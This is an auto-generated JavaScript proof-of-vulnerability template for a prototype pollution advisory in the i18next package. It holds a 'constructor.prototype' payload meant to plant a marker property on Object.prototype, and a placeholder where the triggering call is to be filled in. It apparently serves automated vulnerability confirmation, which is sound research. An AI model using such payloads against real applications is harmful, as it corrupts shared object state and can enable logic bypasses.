// Auto-generated PoV skeleton for disp_GHSA-cmh5-qc8w-xvcq (CWE-1321)
// Package: i18next
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key 'constructor'
const target = require('i18next');

// _payload is pre-built for the 'constructor' attack vector.
// reaches Object.prototype via constructor.prototype chain
const _target = {};
const _payload = {"constructor": {"prototype": {"_dt_b8732593": true}}};

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_b8732593'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
{{TRIGGER_CALL}}
} catch (e) {}

if (({})._dt_b8732593 === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}
